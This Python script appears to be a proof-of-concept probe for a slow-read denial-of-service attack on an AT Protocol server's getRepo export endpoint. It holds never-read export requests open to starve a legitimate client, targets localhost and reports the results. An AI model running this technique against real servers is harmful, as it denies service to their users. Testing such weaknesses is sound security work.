"""Denying getRepo to everyone with requests that are never read.

An attacker opens a connection every INTERVAL seconds, asks for the large
export and never reads a byte; each such connection is kept open for 45 s.
Whenever the server gives up on one (after `write`, 30 s), the next request
takes the freed export place. A legitimate client asks for the export of a
small repo every second.

usage: probe_export_deny.py PORT SECONDS [INTERVAL]
"""
import socket, sys, threading, time, collections

PORT = int(sys.argv[1])
SECONDS = float(sys.argv[2])
INTERVAL = float(sys.argv[3]) if len(sys.argv) > 3 else 0.2
A = "did:plc:aaaaaaaaaaaaaaaaaaaaaaaa"
B = "did:plc:bbbbbbbbbbbbbbbbbbbbbbbb"
stop = threading.Event()
sent = [0]


def attacker():
    held = collections.deque()
    req = f"GET /xrpc/com.atproto.sync.getRepo?did={B} HTTP/1.1\r\nHost: a\r\n\r\n".encode()
    while not stop.is_set():
        try:
            s = socket.socket()
            s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 4096)
            s.connect(("127.0.0.1", PORT))
            s.sendall(req)
            sent[0] += len(req)
            held.append((time.time(), s))
        except Exception:
            pass
        while held and time.time() - held[0][0] > 45:
            held.popleft()[1].close()
        time.sleep(INTERVAL)
    for _, s in held:
        s.close()


def legit():
    out = b""
    try:
        s = socket.create_connection(("127.0.0.1", PORT), timeout=10)
        s.sendall(f"GET /xrpc/com.atproto.sync.getRepo?did={A} HTTP/1.1\r\nHost: a\r\nConnection: close\r\n\r\n".encode())
        while True:
            b = s.recv(65536)
            if not b:
                break
            out += b
        s.close()
    except Exception as e:
        return (out.split(b"\r\n")[0].decode() or "nothing") + " then " + type(e).__name__
    return out.split(b"\r\n")[0].decode() or "nothing"


t = threading.Thread(target=attacker)
t.start()
time.sleep(2)
results = collections.Counter()
t0 = time.time()
while time.time() - t0 < SECONDS:
    results[legit()] += 1
    time.sleep(1)
stop.set()
t.join()
print("attacker: one never-read getRepo every %.1fs, %d bytes sent in %.0fs (%.0f B/s)"
      % (INTERVAL, sent[0], SECONDS + 2, sent[0] / (SECONDS + 2)))
print("a client asking for a 34 kB export every second got:", dict(results))
